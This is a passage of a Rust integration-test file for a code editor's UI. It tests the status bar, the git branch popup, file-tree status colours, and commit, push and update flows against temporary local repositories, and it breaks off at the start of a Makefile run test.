    fs::write(dir.join("a.go"), "package a // feat\n").unwrap();
    fs::write(dir.join("b.go"), "package b // feat\n").unwrap();
    g(&dir, &["commit", "-qam", "feat"]);
    g(&dir, &["switch", "-q", "main"]);
    h.app.reopen(&h.ctx.clone(), dir.clone());
    h.ws().editor.open(&dir.join("a.go"));
    h.ws().editor.open(&dir.join("b.go"));
    h.frame(vec![]);
    h.until("the repository", |h| h.ws().git.branch().is_some());
    h
}

impl Harness {
    fn until(&mut self, what: &str, done: impl Fn(&mut Harness) -> bool) {
        let start = std::time::Instant::now();
        while !done(self) {
            assert!(
                start.elapsed() < std::time::Duration::from_secs(30),
                "timed out waiting for {what}"
            );
            std::thread::sleep(std::time::Duration::from_millis(10));
            self.frame(vec![]);
        }
    }

    fn status_texts(&mut self) -> Vec<String> {
        let settings = self.app.settings.clone();
        let ws = self.ws();
        let branch = ws.git.branch();
        crate::panels::status_bar::items(&ws.editor, &settings, branch.as_deref(), &[])
            .into_iter()
            .map(|i| i.text)
            .collect()
    }

    fn doc_named(&mut self, name: &str) -> &mut crate::panels::editor::Doc {
        let dir = self.dir.clone();
        self.ws()
            .editor
            .docs
            .iter_mut()
            .find(|d| d.path.as_deref() == Some(dir.join(name).as_path()))
            .unwrap()
    }
}

#[test]
fn the_lock_in_the_status_bar_toggles_read_only() {
    let mut h = Harness::new("read-only-lock");
    let file = h.dir.join("main.go");
    h.frame(vec![]);
    h.click("Make file read-only");
    h.frame(vec![]);
    assert!(h.ws().editor.active_doc().unwrap().read_only);
    assert!(fs::metadata(&file).unwrap().permissions().readonly());
    h.click("Make file writable");
    h.frame(vec![]);
    assert!(!h.ws().editor.active_doc().unwrap().read_only);
    assert!(!fs::metadata(&file).unwrap().permissions().readonly());
}

#[test]
fn toggle_read_only_is_a_command() {
    let mut h = Harness::new("read-only-command");
    assert_eq!(
        crate::commands::get(Cmd::ToggleReadOnly).title,
        "Toggle Read-Only"
    );
    h.menu(Cmd::ToggleReadOnly);
    assert!(h.ws().editor.active_doc().unwrap().read_only);
    h.menu(Cmd::ToggleReadOnly);
    assert!(!h.ws().editor.active_doc().unwrap().read_only);
}

#[test]
fn the_status_bar_lines_up_with_the_editors_edges() {
    let mut h = branch_project("status-align");
    h.until("the bookmark scan", |h| h.ws().bookmarks.index.ready);
    h.frame(vec![]);
    let bounds = |h: &Harness, f: &dyn Fn(&str) -> bool| {
        h.nodes
            .iter()
            .find(|(_, n)| n.label().is_some_and(f))
            .and_then(|(_, n)| n.bounds())
    };
    let strip = f64::from(crate::theme::TOOL_STRIP_WIDTH);
    // The Activity icon, last, ends at the right edge: the window is 1200
    // wide and the right-hand icons take the strip's width. The lock is
    // before it, and the branch before that. (Its name says whether
    // anything is unread, and the log is shared by tests running at once.)
    let activity = bounds(&h, &|l| l.starts_with("Activity") || l == "Hide Activity")
        .expect("the Activity icon in the status bar");
    assert!(
        (activity.x1 - (1200.0 - strip)).abs() < 1.0,
        "ends at {}",
        activity.x1
    );
    let lock = bounds(&h, &|l| l == "Make file read-only").expect("the lock in the status bar");
    assert!(lock.x1 < activity.x0);
    let branch = bounds(&h, &|l| l.ends_with(" main")).expect("the branch in the status bar");
    assert!(branch.x1 < lock.x0);
    // The counts start at the left edge, bookmarks first.
    let marks = bounds(&h, &|l| l.starts_with("Bookmarks: ")).expect("the bookmarks count");
    let links = bounds(&h, &|l| l.starts_with("Links: ")).expect("the links count");
    assert!((marks.x0 - strip).abs() < 4.0, "starts at {}", marks.x0);
    assert!(marks.x1 < links.x0);
    assert!(links.x1 < 600.0, "on the left");
}

#[test]
fn the_branch_follows_checkouts_made_outside() {
    let mut h = branch_project("br-outside");
    assert_eq!(h.ws().git.branch().as_deref(), Some("main"));
    assert!(h.status_texts().iter().any(|t| t.ends_with(" main")));
    crate::git::tests::git_isolated(&h.dir.clone(), &["switch", "-q", "feat/x"]);
    h.wait(2.5); // the disk check
    h.until("the new branch", |h| {
        h.ws().git.branch().as_deref() == Some("feat/x")
    });
    assert!(h.status_texts().iter().any(|t| t.ends_with(" feat/x")));
    // The clean tabs picked up the branch's files.
    h.until("reloads", |h| h.doc_named("a.go").text.contains("feat"));
}

#[test]
fn checking_out_from_the_popup_reloads_clean_tabs_and_guards_edited_ones() {
    let mut h = branch_project("br-popup");
    // Edit b.go in the editor (not saved).
    let doc = h.doc_named("b.go");
    let end = doc.text.chars().count();
    doc.replace_ranges(&[(end..end, "// mine\n".into())], None);
    h.app.handle(&h.ctx.clone(), Action::Branches(None));
    h.until("the branch list", |h| h.ws().git.branches().is_some());
    h.settle();
    assert!(h.has_button("feat/x"), "the branch is listed");
    h.type_text("feat");
    h.key_with(Key::Enter, Modifiers::NONE);
    h.frame(vec![]);
    // Enter opens the branch's options; it doesn't check out yet (#6).
    assert!(h.ws().branch_popup.open);
    assert_eq!(h.ws().branch_popup.submenu_for_test(), Some("feat/x"));
    assert_eq!(h.ws().git.branch().as_deref(), Some("main"));
    // Enter again runs the first option, Checkout.
    h.key_with(Key::Enter, Modifiers::NONE);
    h.until("the checkout", |h| {
        h.ws().git.branch().as_deref() == Some("feat/x")
    });
    h.frame(vec![]);
    assert!(!h.ws().branch_popup.open, "the popup closes");
    assert!(
        h.doc_named("a.go").text.contains("feat"),
        "clean tab reloaded"
    );
    let b = h.doc_named("b.go");
    assert!(b.text.contains("// mine"), "edits kept");
    assert_eq!(b.external, Some(crate::panels::editor::External::Changed));
}

/// The branch popup, open on `branch_project`'s branches.
fn open_branch_popup(h: &mut Harness) {
    h.app.handle(&h.ctx.clone(), Action::Branches(None));
    wait_for_branch_rows(h);
}

/// Until the opened branch popup shows its branches: drawn, not only
/// listed. A new popup is measured, unseen, for a frame, so how many frames
/// that takes depends on when the list came in (#47).
fn wait_for_branch_rows(h: &mut Harness) {
    h.until("the branches on screen", |h| h.button("main").is_some());
}

/// #47: when git lists the branches before the popup's first frame, the
/// rows are drawn a frame later than when the list comes in after it, so
/// a fixed number of frames was sometimes one short ("no feat/x").
#[test]
fn the_branch_rows_are_on_screen_however_quickly_git_answers() {
    let mut h = branch_project("br-quick-git");
    h.app.handle(&h.ctx.clone(), Action::Branches(None));
    let start = std::time::Instant::now();
    while h.ws().git.branches().is_none() {
        assert!(start.elapsed() < std::time::Duration::from_secs(30));
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    wait_for_branch_rows(&mut h);
    assert!(h.button("feat/x").is_some(), "feat/x is drawn");
}

#[test]
fn clicking_a_branch_opens_its_options_without_checking_out() {
    let mut h = branch_project("br-click");
    open_branch_popup(&mut h);
    h.click("feat/x");
    assert!(h.ws().branch_popup.open, "the popup stays open");
    assert_eq!(h.ws().branch_popup.submenu_for_test(), Some("feat/x"));
    assert_eq!(h.ws().git.branch().as_deref(), Some("main"), "no checkout");
    h.settle(); // a new popup is measured, unseen, for a frame
    assert!(h.has_button("Checkout"), "its options are shown");
    // Esc closes the options first, then the popup.
    h.key_with(Key::Escape, Modifiers::NONE);
    assert!(h.ws().branch_popup.open);
    assert_eq!(h.ws().branch_popup.submenu_for_test(), None);
    h.key_with(Key::Escape, Modifiers::NONE);
    assert!(!h.ws().branch_popup.open);
}

/// Where egui takes the pointer for the button labelled `label`: its rect
/// as far as it shows. A row half scrolled out of a list answers only in the
/// part that shows; one scrolled away entirely, nowhere.
fn visible_rect(h: &Harness, label: &str) -> Option<egui::Rect> {
    let node = h.button(label).unwrap_or_else(|| panic!("no {label}"));
    let b = h.nodes.iter().find(|(id, _)| *id == node)?.1.bounds()?;
    h.ctx.viewport(|vp| {
        let widgets = &vp.prev_pass.widgets;
        widgets
            .layer_ids()
            .flat_map(|layer| widgets.get_layer(layer))
            .filter(|w| w.sense.senses_click())
            .find(|w| {
                (f64::from(w.rect.min.x) - b.x0).abs() < 0.5
                    && (f64::from(w.rect.min.y) - b.y0).abs() < 0.5
                    && (f64::from(w.rect.max.y) - b.y1).abs() < 0.5
            })
            .map(|w| w.interact_rect)
            .filter(|r| r.is_positive())
    })
}

/// The v1.0.3 release build: a branch row cut off by the bottom of the
/// list was hovered in its middle, outside the part that shows, so its
/// options never opened. Whether a row was cut, and by how much, came from
/// the popup's size, which varied with the machine and the project's path.
#[test]
fn hovering_a_row_cut_off_by_the_list_edge_opens_its_options() {
    let mut h = branch_project("br-cut");
    let dir = h.dir.clone();
    for i in 0..30 {
        crate::git::tests::git_isolated(&dir, &["branch", &format!("topic/t{i:02}")]);
    }
    open_branch_popup(&mut h);
    let rows: Vec<String> = (0..30).map(|i| format!("topic/t{i:02}")).collect();
    let bounds = |h: &Harness, label: &str| {
        let node = h.button(label).unwrap();
        h.nodes
            .iter()
            .find(|(id, _)| *id == node)
            .unwrap()
            .1
            .bounds()
            .unwrap()
    };
    // The first row wholly below the list's bottom edge, and that edge:
    // where the rows beside it (same left edge) stop showing.
    let target = rows
        .iter()
        .find(|r| visible_rect(&h, r).is_none())
        .expect("the list scrolls")
        .clone();
    let left = bounds(&h, &target).x0;
    let edge = h
        .nodes
        .iter()
        .filter(|(_, n)| n.bounds().is_some_and(|b| b.x0 == left))
        .filter_map(|(_, n)| visible_rect(&h, n.label()?))
        .map(|v| f64::from(v.max.y))
        .fold(0.0, f64::max);
    // Scroll it up until a sliver shows: the pointer rests on an action,
    // which a hover doesn't open.
    let by = (bounds(&h, &target).y0 - edge + 6.0) as f32;
    h.frame(vec![
        Event::PointerMoved(button_centre(&h, "Update Project…")),
        Event::MouseWheel {
            unit: egui::MouseWheelUnit::Point,
            delta: egui::vec2(0.0, -by),
            phase: egui::TouchPhase::Move,
            modifiers: Modifiers::NONE,
            source: egui::MouseWheelSource::Trackpad,
        },
    ]);
    let mut last = None;
    while last != Some(bounds(&h, &target).y0) {
        last = Some(bounds(&h, &target).y0);
        h.settle();
    }
    let b = bounds(&h, &target);
    let shown = visible_rect(&h, &target).expect("a sliver shows");
    assert!(
        f64::from(shown.height()) < (b.y1 - b.y0) / 2.0,
        "less than half of {target} shows: {shown:?} of {b:?}"
    );
    assert_eq!(h.ws().branch_popup.submenu_for_test(), None);

    h.frame(vec![Event::PointerMoved(button_centre(&h, &target))]);
    h.wait(0.4);
    assert_eq!(
        h.ws().branch_popup.submenu_for_test(),
        Some(target.as_str())
    );
}

#[test]
fn hovering_a_branch_opens_its_options() {
    let mut h = branch_project("br-hover");
    open_branch_popup(&mut h);
    let at = button_centre(&h, "feat/x");
    h.frame(vec![Event::PointerMoved(at)]);
    h.frame(vec![]);
    assert_eq!(h.ws().branch_popup.submenu_for_test(), None, "not at once");
    h.wait(0.4);
    assert_eq!(h.ws().branch_popup.submenu_for_test(), Some("feat/x"));
    assert_eq!(h.ws().git.branch().as_deref(), Some("main"), "no checkout");
}

/// Where to put the pointer to hover the button labelled `label`: the
/// middle of the part that shows. A row half scrolled out of a list answers
/// only there, so its own middle can miss it (the v1.0.3 release build).
fn button_centre(h: &Harness, label: &str) -> egui::Pos2 {
    visible_rect(h, label)
        .unwrap_or_else(|| panic!("{label} is scrolled out of sight"))
        .center()
}

#[test]
fn esc_closes_options_opened_by_a_resting_pointer() {
    let mut h = branch_project("br-rest-esc");
    open_branch_popup(&mut h);
    let at = button_centre(&h, "feat/x");
    h.frame(vec![Event::PointerMoved(at)]);
    h.wait(0.5);
    assert_eq!(h.ws().branch_popup.submenu_for_test(), Some("feat/x"));
    // The pointer stays put: Esc still closes the options, then the popup.
    h.key_with(Key::Escape, Modifiers::NONE);
    h.wait(0.5);
    assert_eq!(h.ws().branch_popup.submenu_for_test(), None, "stays closed");
    h.key_with(Key::Escape, Modifiers::NONE);
    assert!(!h.ws().branch_popup.open);
}

#[test]
fn typing_under_a_resting_pointer_opens_no_options() {
    let mut h = branch_project("br-rest-type");
    open_branch_popup(&mut h);
    // The first row: after the search, feat/x is drawn there.
    let at = button_centre(&h, "Update Project…");
    h.frame(vec![Event::PointerMoved(at)]);
    // Typing moves the rows under the pointer; that isn't a hover.
    h.type_text("feat");
    h.settle(); // the new rows are drawn under the pointer
    h.wait(0.5);
    assert_eq!(h.ws().branch_popup.submenu_for_test(), None);
}

#[test]
fn open_options_follow_their_branch_when_the_list_changes() {
    let mut h = branch_project("br-follow");
    open_branch_popup(&mut h);
    h.type_text("feat/x");
    h.key_with(Key::Enter, Modifiers::NONE);
    h.settle();
    h.settle(); // a new popup is measured, unseen, for a frame
    assert!(h.has_button("Checkout"));
    // Clear the search: the list grows, and feat/x moves down.
    h.ws().branch_popup.query.clear();
    h.settle();
    h.settle();
    assert_eq!(h.ws().branch_popup.submenu_for_test(), Some("feat/x"));
    assert!(h.has_button("Checkout"), "the options are still shown");
}

#[test]
fn the_options_menu_is_driven_by_the_keyboard() {
    let mut h = branch_project("br-keys");
    open_branch_popup(&mut h);
    h.type_text("feat");
    h.key_with(Key::Enter, Modifiers::NONE);
    h.frame(vec![]);
    assert_eq!(h.ws().branch_popup.submenu_for_test(), Some("feat/x"));
    // The second option: New Branch from 'feat/x'…
    h.key_with(Key::ArrowDown, Modifiers::NONE);
    h.key_with(Key::Enter, Modifiers::NONE);
    h.frame(vec![]);
    assert!(
        matches!(
            &h.ws().branch_popup.prompt,
            Some(crate::panels::branches::Prompt::NewBranch { from: Some(f), .. }) if f == "feat/x"
        ),
        "{:?}",
        h.ws().branch_popup.prompt
    );
}

#[test]
fn the_tree_colours_files_by_git_status_without_the_commit_panel() {
    use crate::git::work::Status;
    use crate::panels::file_tree::tints::Tint;
    let mut h = branch_project("tree-tints");
    h.ws().layout.side = Some(SideTool::Project);
    let dir = h.dir.clone();
    fs::write(dir.join(".gitignore"), "build/\n").unwrap();
    fs::create_dir(dir.join("build")).unwrap();
    fs::write(dir.join("build/out.bin"), "x").unwrap();
    fs::write(dir.join("b.go"), "package b // changed\n").unwrap();
    fs::write(dir.join("new.go"), "package n\n").unwrap();
    h.wait(2.5); // the disk check
    let tint =
        |h: &mut Harness, name: &str, is_dir: bool| h.ws().file_tree.tint(&dir.join(name), is_dir);
    h.until("the colours", |h| {
        tint(h, "b.go", false) == Some(Tint::Status(Status::Modified))
    });
    assert_eq!(
        tint(&mut h, "new.go", false),
        Some(Tint::Status(Status::Untracked))
    );
    assert_eq!(tint(&mut h, "build", true), Some(Tint::Ignored));
    assert_eq!(tint(&mut h, "a.go", false), None);
    // An edit not yet saved shows at once, as in the Commit panel.
    let doc = h.doc_named("a.go");
    doc.replace_ranges(&[(0..0, "// mine\n".into())], None);
    h.settle();
    assert_eq!(
        tint(&mut h, "a.go", false),
        Some(Tint::Status(Status::Modified))
    );
}

#[test]
fn git_status_is_not_polled_with_the_side_panel_hidden() {
    let mut h = branch_project("tree-hidden");
    h.ws().layout.side = None;
    fs::write(h.dir.join("new.go"), "package n\n").unwrap();
    h.wait(2.5);
    // Git runs on its own thread: give a status time to land if one was asked for.
    std::thread::sleep(std::time::Duration::from_millis(500));
    h.settle();
    let listed = |h: &mut Harness| {
        h.ws()
            .git
            .changes()
            .is_some_and(|c| c.iter().any(|c| c.path.ends_with("new.go")))
    };
    assert!(!listed(&mut h), "no status while nothing shows it");
    h.ws().layout.side = Some(SideTool::Project);
    h.wait(2.5);
    h.until("the status", listed);
}

#[test]
fn the_welcome_screen_shows_the_problems_a_project_was_closed_with() {
    let mut h = Harness::with_files("welcome-badges", &[("bad.yaml", "a: b: c\n")]);
    let dir = h.dir.clone();
    h.ws().editor.open(&dir.join("bad.yaml"));
    h.until("the YAML check", |h| {
        h.ws().problem_counts() == Some((1, 0))
    });
    h.settle();
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    h.settle();
    h.settle();
    let badge = format!("{} 1", egui_phosphor::regular::WARNING_CIRCLE);
    assert!(
        h.has_label_text(&badge),
        "the error badge on the Welcome screen"
    );
}

#[test]
fn leaving_before_the_checks_report_keeps_the_last_problem_count() {
    let mut h = Harness::with_files("welcome-keep", &[("ok.yaml", "a: b\n")]);
    let dir = h.dir.clone();
    h.app.project_stats.record_problems(&dir, (3, 0));
    h.settle();
    h.settle();
    // Nothing has reported (no gopls here, the YAML is clean): the last
    // known count stands.
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    h.settle();
    let saved = h.app.project_stats.saved(&dir).and_then(|s| s.problems);
    assert_eq!(saved, Some((3, 0)));
}

#[test]
fn the_welcome_screen_says_when_gh_needs_signing_in() {
    use crate::project_stats::{GhHint, Saved};
    let mut h = Harness::new("welcome-gh-hint");
    let dir = h.dir.clone();
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    h.settle();
    assert!(
        !h.has_label_text(GhHint::SignIn.text()),
        "no hint by default"
    );
    h.app.project_stats.set_for_test(
        &dir,
        Saved {
            gh_failed: Some(GhHint::SignIn),
            ..Saved::default()
        },
    );
    h.settle();
    assert!(h.has_label_text(GhHint::SignIn.text()));
}

#[test]
fn a_refused_checkout_keeps_the_branch_and_says_why() {
    let mut h = branch_project("br-refused");
    fs::write(h.dir.join("a.go"), "package a // uncommitted\n").unwrap();
    h.ws()
        .git
        .run(crate::git::Action::Checkout("feat/x".into()));
    h.until("git's answer", |h| !h.ws().notices.said.is_empty());
    let toast = h.ws().notices.said[0].clone();
    assert!(toast.error);
    assert_eq!(toast.title, "Checking out feat/x failed");
    assert!(
        toast.body.contains("would be overwritten"),
        "{}",
        toast.body
    );
    assert_eq!(h.ws().git.branch().as_deref(), Some("main"));
}

#[test]
fn folders_outside_git_show_no_branch() {
    let mut h = Harness::new("br-none");
    h.until("the lookup", |h| h.ws().git.is_repo().is_some());
    assert!(
        !h.status_texts()
            .iter()
            .any(|t| t.contains('\u{E278}') || t.contains("main"))
    );
    let ctx = h.ctx.clone();
    let state = h.app.command_state(&ctx);
    assert_eq!(
        crate::commands::available(Cmd::Branches, &state),
        Err("Not a Git repository")
    );
}

#[test]
fn new_branch_from_the_menu_and_favourites_persist() {
    let mut h = branch_project("br-new");
    h.menu(Cmd::NewBranch);
    h.settle();
    h.type_text("fix/typo");
    h.click("Create");
    h.until("the new branch", |h| {
        h.ws().git.branch().as_deref() == Some("fix/typo")
    });
    // Star feat/x: it's saved for the project.
    h.app.handle(&h.ctx.clone(), Action::Branches(None));
    h.until("the list", |h| {
        h.ws()
            .git
            .branches()
            .is_some_and(|b| b.iter().any(|b| b.name == "fix/typo"))
    });
    h.settle();
    let root = h.dir.clone();
    // Toggle through the popup's own method (the star is a small target).
    h.ws()
        .branch_popup
        .open(&root, egui::pos2(10.0, 10.0), false);
    let saved = |h: &Harness| {
        fs::read_to_string(h.dir.join(".acky/cache/branches.toml")).unwrap_or_default()
    };
    assert!(!saved(&h).contains("feat/x"));
    h.ws().branch_popup.toggle_favourite_for_test("feat/x");
    assert!(saved(&h).contains("feat/x"));
}

#[test]
fn the_new_terminal_plus_lines_up_with_the_tabs() {
    // #10: the + sat lower than the tabs beside it.
    let mut h = Harness::new("tab-plus");
    h.menu(Cmd::FindInFiles);
    h.settle();
    let tab = button_centre(&h, "Find in Files");
    let plus = button_centre(&h, &crate::commands::tooltip(Cmd::NewTerminal));
    assert!(
        (tab.y - plus.y).abs() < 0.5,
        "tab at {}, + at {}",
        tab.y,
        plus.y
    );
}

#[test]
fn the_status_bar_indent_is_per_file() {
    let mut h = Harness::new("status-indent");
    assert!(h.status_texts().contains(&"Tab".to_owned()));
    let active = h.ws().editor.active;
    h.ws().editor.docs[active].indent = Some((true, 2));
    assert!(h.status_texts().contains(&"2 spaces".to_owned()));
    assert!(h.status_texts().contains(&"LF".to_owned()));
}

// ---- commit, push and update (#15) --------------------------------------------

/// A repository with a.txt and b.txt committed and pushed to a bare
/// remote, plus a second clone of that remote (to push "someone else's"
/// commits). The temp folders live as long as the returned guards.
fn commit_project(
    name: &str,
) -> (
    Harness,
    tempfile::TempDir,
    std::path::PathBuf,
    tempfile::TempDir,
) {
    let g = |dir: &std::path::Path, args: &[&str]| crate::git::tests::git_isolated(dir, args);
    let mut h = Harness::with_files(name, &[("a.txt", "a\n"), ("b.txt", "b\n")]);
    let dir = h.dir.clone();
    let remote = tempfile::tempdir().unwrap();
    g(remote.path(), &["init", "-q", "--bare", "-b", "main"]);
    g(&dir, &["init", "-q", "-b", "main"]);
    g(&dir, &["add", "."]);
    g(&dir, &["commit", "-q", "-m", "first"]);
    g(
        &dir,
        &["remote", "add", "origin", remote.path().to_str().unwrap()],
    );
    g(&dir, &["push", "-q", "-u", "origin", "main"]);
    let other = tempfile::tempdir().unwrap();
    g(
        other.path(),
        &["clone", "-q", remote.path().to_str().unwrap(), "clone"],
    );
    let clone = other.path().join("clone");
    h.app.reopen(&h.ctx.clone(), dir.clone());
    h.frame(vec![]);
    h.until("the repository", |h| h.ws().git.branch().is_some());
    (h, remote, clone, other)
}

impl Harness {
    fn git_out(&self, args: &[&str]) -> String {
        let out = std::process::Command::new("git")
            .arg("-C")
            .arg(&self.dir)
            .args(args)
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout).trim().to_owned()
    }

    fn last_notice(&mut self) -> Option<crate::panels::notices::Notice> {
        self.ws().notices.said.last().cloned()
    }

    fn wait_notice(&mut self) -> crate::panels::notices::Notice {
        self.until("a notification", |h| {
            h.ws().git.busy().is_none() && !h.ws().notices.said.is_empty()
        });
        self.last_notice().unwrap()
    }

    fn commit_tool(&mut self) {
        self.menu(Cmd::Commit);
        self.until("the changes", |h| {
            h.ws().git.changes().is_some_and(|c| !c.is_empty())
        });
        self.settle();
    }
}

#[test]
fn committing_takes_only_the_ticked_file_as_on_screen() {
    let (mut h, _remote, _clone, _other) = commit_project("commit-select");
    let dir = h.dir.clone();
    // A staged outside the app; B edited in the editor (not saved);
    // C new and untracked.
    fs::write(dir.join("a.txt"), "a staged\n").unwrap();
    crate::git::tests::git_isolated(&dir, &["add", "a.txt"]);
    fs::write(dir.join("c.txt"), "c\n").unwrap();
    h.ws().editor.open(&dir.join("b.txt"));
    h.frame(vec![]);
    let doc = h.doc_named("b.txt");
    doc.replace_ranges(&[(0..1, "B (unsaved)".into())], None);
    // The unsaved edit isn't on disk yet, so git doesn't list B: the
    // commit saves first. Tick B, untick A.
    h.commit_tool();
    h.ws().commit.ticked.clear();
    h.ws().commit.ticked.insert(dir.join("b.txt"));
    h.type_text("Change B");
    assert_eq!(
        h.ws().commit.message,
        "Change B",
        "⌘K put the cursor in the message"
    );
    h.click("Commit");
    let toast = h.wait_notice();
    assert!(!toast.error, "{toast:?}");
    assert_eq!(
        h.git_out(&["show", "--name-only", "--format=", "HEAD"]),
        "b.txt"
    );
    assert_eq!(h.git_out(&["show", "HEAD:b.txt"]), "B (unsaved)");
    assert_eq!(
        h.git_out(&["diff", "--cached", "--name-only"]),
        "a.txt",
        "A still staged"
    );
    assert_eq!(
        h.git_out(&["ls-files", "--others", "--exclude-standard"]),
        "c.txt",
        "C still untracked"
    );
    assert!(
        h.ws().commit.message.is_empty(),
        "message cleared after committing"
    );
}

#[test]
fn a_failed_commit_keeps_the_message_and_doesnt_push() {
    let (mut h, remote, _clone, _other) = commit_project("commit-hook");
    let dir = h.dir.clone();
    let hook = dir.join(".git/hooks/pre-commit");
    fs::write(&hook, "#!/bin/sh\necho 'no commits today' >&2\nexit 1\n").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&hook, fs::Permissions::from_mode(0o755)).unwrap();
    }
    fs::write(dir.join("b.txt"), "b changed\n").unwrap();
    h.commit_tool();
    h.type_text("Try");
    let remote_head = |r: &std::path::Path| {
        let out = std::process::Command::new("git")
            .args(["--git-dir", r.to_str().unwrap(), "rev-parse", "main"])
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout).into_owned()
    };
    let before = remote_head(remote.path());
    h.click("Commit and Push");
    let toast = h.wait_notice();
    assert!(toast.error);
    assert!(toast.body.contains("no commits today"), "{}", toast.body);
    assert_eq!(h.ws().commit.message, "Try", "kept for another go");
    assert!(
        h.ws().commit.ticked.contains(&dir.join("b.txt")),
        "ticks kept"
    );
    assert_eq!(remote_head(remote.path()), before, "nothing pushed");
}

#[test]
fn push_offers_an_upstream_and_never_forces_a_rejected_push() {
    let (mut h, _remote, clone, _other) = commit_project("push-dialog");
    let dir = h.dir.clone();
    let g = |d: &std::path::Path, args: &[&str]| crate::git::tests::git_isolated(d, args);
    // A new branch with one commit: the dialog offers to set its upstream.
    g(&dir, &["switch", "-q", "-c", "feat"]);
    fs::write(dir.join("b.txt"), "feature\n").unwrap();
    g(&dir, &["commit", "-qam", "Feature"]);
    h.menu(Cmd::Push);
    h.until("outgoing commits", |h| {
        h.ws()
            .commit
            .push
            .as_ref()
            .is_some_and(|d| matches!(d.outgoing, crate::panels::diff::Load::Ready(_)))
    });
    h.settle();
    assert_eq!(
        h.ws().commit.push.as_ref().unwrap().set_upstream,
        Some(true)
    );
    h.click("Push");
    let toast = h.wait_notice();
    assert_eq!(toast.title, "Pushed feat", "{toast:?}");
    assert!(
        h.git_out(&["rev-parse", "--abbrev-ref", "feat@{upstream}"])
            .ends_with("origin/feat")
    );
    // Someone else pushes to main first: with syncing turned off, our push
    // is rejected and shown.
    h.app.settings.git.update_on_rejected_push = false;
    h.frame(vec![]);
    g(&dir, &["switch", "-q", "main"]);
    fs::write(clone.join("theirs.txt"), "t\n").unwrap();
    g(&clone, &["add", "."]);
    g(&clone, &["commit", "-qm", "Theirs"]);
    g(&clone, &["push", "-q"]);
    fs::write(dir.join("a.txt"), "mine\n").unwrap();
    g(&dir, &["commit", "-qam", "Mine"]);
    h.ws().notices.said.clear();
    h.ws().git.run(crate::git::Action::PushWith {
        branch: "main".into(),
        force_with_lease: false,
        set_upstream: false,
    });
    let toast = h.wait_notice();
    assert!(toast.error);
    assert!(toast.body.contains("rejected"), "{}", toast.body);
    assert_eq!(
        h.git_out(&["log", "-1", "--format=%s", "origin/main"]),
        "first",
        "not forced"
    );
}

#[test]
fn a_push_behind_the_remote_updates_and_pushes_again() {
    let (mut h, _remote, clone, _other) = commit_project("push-sync");
    let dir = h.dir.clone();
    let g = |d: &std::path::Path, args: &[&str]| crate::git::tests::git_isolated(d, args);
    let theirs = |name: &str| {
        g(&clone, &["pull", "-q"]);
        fs::write(clone.join(name), "t\n").unwrap();
        g(&clone, &["add", "."]);
        g(&clone, &["commit", "-qm", name]);
        g(&clone, &["push", "-q"]);
    };
    assert!(h.app.settings.git.update_on_rejected_push, "on by default");
    h.frame(vec![]);
    // A plain push.
    theirs("one.txt");
    fs::write(dir.join("a.txt"), "mine\n").unwrap();
    g(&dir, &["commit", "-qam", "Mine"]);
    h.ws().git.run(crate::git::Action::PushWith {
        branch: "main".into(),
        force_with_lease: false,
        set_upstream: false,
    });
    let toast = h.wait_notice();
    assert_eq!(toast.title, "Updated and pushed main", "{toast:?}");
    // Commit and Push.
    theirs("two.txt");
    fs::write(dir.join("a.txt"), "mine again\n").unwrap();
    h.ws().notices.said.clear();
    h.ws().git.run(crate::git::Action::Commit {
        message: "Mine again".into(),
        paths: vec![dir.join("a.txt")],
        amend: false,
        push: true,
    });
    let toast = h.wait_notice();
    assert_eq!(toast.title, "Committed, updated and pushed", "{toast:?}");
    // Merged (the default), so the merge commit is on top.
    assert!(
        h.git_out(&["log", "--format=%s", "origin/main"])
            .contains("Mine again")
    );
}

#[test]
fn update_project_pulls_and_keeps_local_edits() {
    let (mut h, _remote, clone, _other) = commit_project("update-project");
    let dir = h.dir.clone();
    let g = |d: &std::path::Path, args: &[&str]| crate::git::tests::git_isolated(d, args);
    fs::write(clone.join("theirs.txt"), "t\n").unwrap();
    g(&clone, &["add", "."]);
    g(&clone, &["commit", "-qm", "Theirs"]);
    g(&clone, &["push", "-q"]);
    // An edit in the editor (unsaved: Update saves it first).
    h.ws().editor.open(&dir.join("a.txt"));
    h.frame(vec![]);
    h.doc_named("a.txt")
        .replace_ranges(&[(0..1, "A local".into())], None);
    h.app.settings.git.rebase_on_update = true;
    h.menu(Cmd::UpdateProject);
    let toast = h.wait_notice();
    assert!(!toast.error, "{toast:?}");
    assert!(dir.join("theirs.txt").exists());
    assert_eq!(fs::read_to_string(dir.join("a.txt")).unwrap(), "A local\n");
    assert_eq!(h.git_out(&["stash", "list"]), "", "stash popped");
}

// ---- running and the debugger (#30, #60) ---------------------------------

const DEBUG_MAIN: &str = "package main\n\nimport \"fmt\"\n\nfunc main() {\n\ttotal := 0\n\tfor i := 1; i <= 3; i++ {\n\t\ttotal += i\n\t}\n\tfmt.Println(\"total\", total)\n}\n";

fn go_project(name: &str) -> Harness {
    let mut h = Harness::with_files(
        name,
        &[
            ("go.mod", "module example.com/r\n\ngo 1.21\n"),
            ("main.go", DEBUG_MAIN),
            ("Makefile", DEBUG_MAKEFILE),
            (
                "main_test.go",
                "package main\n\nimport \"testing\"\n\nfunc TestSum(t *testing.T) {}\n",
            ),
        ],
    );
    let dir = h.dir.clone();
    h.app.reopen(&h.ctx.clone(), dir.clone());
    h.ws().editor.open(&dir.join("main.go"));
    h.frame(vec![]);
    h
}

impl Harness {
    fn tab_text(&mut self, name: &str) -> String {
        let tab = self
            .ws()
            .terminal
            .tabs
            .iter_mut()
            .find(|t| t.spec.name == name)
            .expect("the tab");
        tab.session
            .as_mut()
            .map(|s| s.screen_lines().join("\n"))
            .unwrap_or_default()
    }

    /// The tab's exit message, once its process ended.
    fn tab_exit(&mut self, name: &str) -> Option<String> {
        self.ws()
            .terminal
            .tabs
            .iter()
            .find(|t| t.spec.name == name)
            .and_then(|t| t.exited().map(str::to_owned))
    }
}

#[test]
fn run_and_stop_follow_the_makefiles_run_target() {
    let mut h = Harness::with_files(
        "run-target",
        &[(
            "Makefile",
